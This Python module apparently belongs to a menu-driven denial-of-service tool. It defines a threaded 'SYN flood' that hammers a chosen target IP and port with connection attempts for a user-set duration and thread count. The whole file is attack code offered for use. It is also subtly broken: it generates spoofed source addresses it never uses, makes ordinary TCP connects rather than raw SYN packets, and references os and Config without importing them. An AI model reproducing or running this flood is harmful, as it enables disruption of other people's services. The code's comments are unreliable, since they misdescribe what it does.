# modules/tcp_flood.py
import socket
import threading
import time
import random
from utils.colors import *

def syn_flood(target_ip, target_port, threads, duration):
    print(f"{GREEN}Starting SYN Flood on {target_ip}:{target_port}{RESET}")
    print(f"{YELLOW}Threads: {threads} | Duration: {duration}s{RESET}")
    
    def worker():
        end_time = time.time() + duration
        
        while time.time() < end_time:
            try:
                # Random source IP and port
                source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                source_port = random.randint(1024, 65535)
                
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                
                # SYN packet
                sock.connect((target_ip, target_port))
                sock.close()
                
            except:
                pass
    
    thread_list = []
    for _ in range(threads):
        t = threading.Thread(target=worker)
        t.start()
        thread_list.append(t)
    
    for t in thread_list:
        t.join()
    
    print(f"{GREEN}SYN Flood completed!{RESET}")

def tcp_menu():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"{CYAN}╔════════════════════════════════════════╗")
    print(f"║         {WHITE}TCP/SYN Flood Options{CYAN}       ║")
    print(f"╚════════════════════════════════════════╝")
    
    threads = int(input(f"{YELLOW}Number of threads (default 200): {RESET}") or "200")
    duration = int(input(f"{YELLOW}Duration in seconds (default 60): {RESET}") or "60")
    
    syn_flood(Config.target_ip, Config.target_port, threads, duration)